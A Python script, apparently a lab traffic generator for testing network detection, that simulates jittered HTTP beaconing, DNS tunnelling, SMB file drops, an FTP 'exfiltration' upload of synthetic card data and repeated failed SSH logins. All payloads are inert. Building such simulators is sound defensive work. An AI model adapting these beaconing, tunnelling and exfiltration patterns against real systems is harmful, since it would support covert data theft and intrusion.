"""Actions that need a loop or crafted content. Every payload is synthetic."""
import base64
import os
import random
import subprocess
import sys
import time


def run(*argv, ok=(0,)):
    code = subprocess.run(argv, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=60).returncode
    if ok and code not in ok:
        raise SystemExit(f"{argv[0]} exited {code}")


def poll(url, count, interval, jitter, agent):
    for _ in range(int(count)):
        run("curl", "-s", "-m", "5", "-A", agent, url)
        time.sleep(float(interval) * random.uniform(1 - float(jitter), 1 + float(jitter)))


def dns_tunnel(server, count):
    rng = random.Random(7)
    for i in range(int(count)):
        blob = base64.b32encode(rng.randbytes(35)).decode().lower().rstrip("=")
        run("dig", "+tries=1", "+time=2", "@" + server, f"{i:03d}{blob[:56]}.tunnel.lab", "TXT")


def smb_put(server, share, name, size):
    with open("/tmp/" + name, "wb") as f:
        # An inert program header for the tool, zeros for the backup.
        f.write((b"MZ" if name.endswith(".exe") else b"PK") + bytes(int(size)))
    run("smbclient", f"//{server}/{share}", "-U", "operator%" + os.environ["LAB_PASSWORD"], "-c",
        f"put /tmp/{name} {name}")


def smb_del(server, share, name):
    run("smbclient", f"//{server}/{share}", "-U", "operator%" + os.environ["LAB_PASSWORD"], "-c", f"del {name}", ok=())


def ftp_exfil(server):
    # Test card number from the public Visa test range, repeated with synthetic names.
    with open("/tmp/customers.csv", "w") as f:
        f.write("name,card\n" + "".join(f"synthetic-{i},4111111111111111\n" for i in range(400)))
    run("curl", "-s", "-T", "/tmp/customers.csv", f"ftp://{server}/customers.csv")


def ssh_typos(server):
    opts = ["-o", "StrictHostKeyChecking=no", "-o", "UserKnownHostsFile=/dev/null", "-o", "NumberOfPasswordPrompts=1"]
    for pw in ("wrong-1", "wrong-2", "wrong-3"):
        run("sshpass", "-p", pw, "ssh", *opts, f"operator@{server}", "true", ok=())
        time.sleep(2)
    run("sshpass", "-p", os.environ["LAB_PASSWORD"], "ssh", *opts, f"operator@{server}", "uptime")


if __name__ == "__main__":
    globals()[sys.argv[1]](*sys.argv[2:])
